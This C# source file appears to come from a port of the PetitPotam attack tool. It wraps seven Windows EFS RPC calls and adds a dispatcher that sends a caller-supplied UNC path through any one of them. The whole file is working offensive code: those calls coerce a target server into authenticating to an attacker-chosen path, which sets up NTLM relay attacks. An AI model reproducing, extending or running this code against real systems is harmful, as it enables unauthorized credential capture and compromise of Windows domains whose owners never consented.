using System;
using System.Runtime.InteropServices;

namespace PetitPotam.CSharp
{
    /// <summary>
    /// P/Invoke wrappers for the seven EFS RPC operations used by PetitPotam.
    /// Implemented via PetitPotam.EfsStub.dll (MIDL-generated stub).
    /// Native stub uses default C calling convention (__cdecl on x86).
    /// </summary>
    internal static class EfsRpcClient
    {
        private const string EfsStubDll = "PetitPotam.EfsStub.dll";

        [DllImport(EfsStubDll, CharSet = CharSet.Unicode, CallingConvention = CallingConvention.Cdecl)]
        public static extern int EfsRpcOpenFileRaw(
            IntPtr bindingHandle,
            out IntPtr hContext,
            [MarshalAs(UnmanagedType.LPWStr)] string fileName,
            int flags);

        [DllImport(EfsStubDll, CharSet = CharSet.Unicode, CallingConvention = CallingConvention.Cdecl)]
        public static extern int EfsRpcEncryptFileSrv(
            IntPtr bindingHandle,
            [MarshalAs(UnmanagedType.LPWStr)] string fileName);

        [DllImport(EfsStubDll, CharSet = CharSet.Unicode, CallingConvention = CallingConvention.Cdecl)]
        public static extern int EfsRpcDecryptFileSrv(
            IntPtr bindingHandle,
            [MarshalAs(UnmanagedType.LPWStr)] string fileName,
            uint openFlag);

        [DllImport(EfsStubDll, CharSet = CharSet.Unicode, CallingConvention = CallingConvention.Cdecl)]
        public static extern uint EfsRpcQueryUsersOnFile(
            IntPtr bindingHandle,
            [MarshalAs(UnmanagedType.LPWStr)] string fileName,
            out IntPtr users);

        [DllImport(EfsStubDll, CharSet = CharSet.Unicode, CallingConvention = CallingConvention.Cdecl)]
        public static extern uint EfsRpcQueryRecoveryAgents(
            IntPtr bindingHandle,
            [MarshalAs(UnmanagedType.LPWStr)] string fileName,
            out IntPtr recoveryAgents);

        [DllImport(EfsStubDll, CharSet = CharSet.Unicode, CallingConvention = CallingConvention.Cdecl)]
        public static extern uint EfsRpcRemoveUsersFromFile(
            IntPtr bindingHandle,
            [MarshalAs(UnmanagedType.LPWStr)] string fileName,
            IntPtr users);

        [DllImport(EfsStubDll, CharSet = CharSet.Unicode, CallingConvention = CallingConvention.Cdecl)]
        public static extern uint EfsRpcAddUsersToFile(
            IntPtr bindingHandle,
            [MarshalAs(UnmanagedType.LPWStr)] string fileName,
            IntPtr encryptionCertificates);

        /// <summary>
        /// Invokes the specified EFS RPC (1-7) and returns the HRESULT/error code.
        /// Returns -1 if the native call throws (e.g. RPC failure, SEH).
        /// </summary>
        public static int Invoke(IntPtr bindingHandle, string uncPath, int apiNumber)
        {
            try
            {
                switch (apiNumber)
                {
                    case 1:
                        IntPtr ctx;
                        return EfsRpcOpenFileRaw(bindingHandle, out ctx, uncPath, 0);
                    case 2:
                        return EfsRpcEncryptFileSrv(bindingHandle, uncPath);
                    case 3:
                        return EfsRpcDecryptFileSrv(bindingHandle, uncPath, 0);
                    case 4:
                        IntPtr u;
                        return (int)EfsRpcQueryUsersOnFile(bindingHandle, uncPath, out u);
                    case 5:
                        IntPtr r;
                        return (int)EfsRpcQueryRecoveryAgents(bindingHandle, uncPath, out r);
                    case 6:
                        return (int)EfsRpcRemoveUsersFromFile(bindingHandle, uncPath, IntPtr.Zero);
                    case 7:
                        return (int)EfsRpcAddUsersToFile(bindingHandle, uncPath, IntPtr.Zero);
                    default:
                        throw new ArgumentOutOfRangeException("apiNumber", "Must be 1-7.");
                }
            }
            catch (SEHException)
            {
                // RPC or native stub threw (e.g. server unreachable, auth failure, access violation)
                return -1;
            }
        }
    }
}
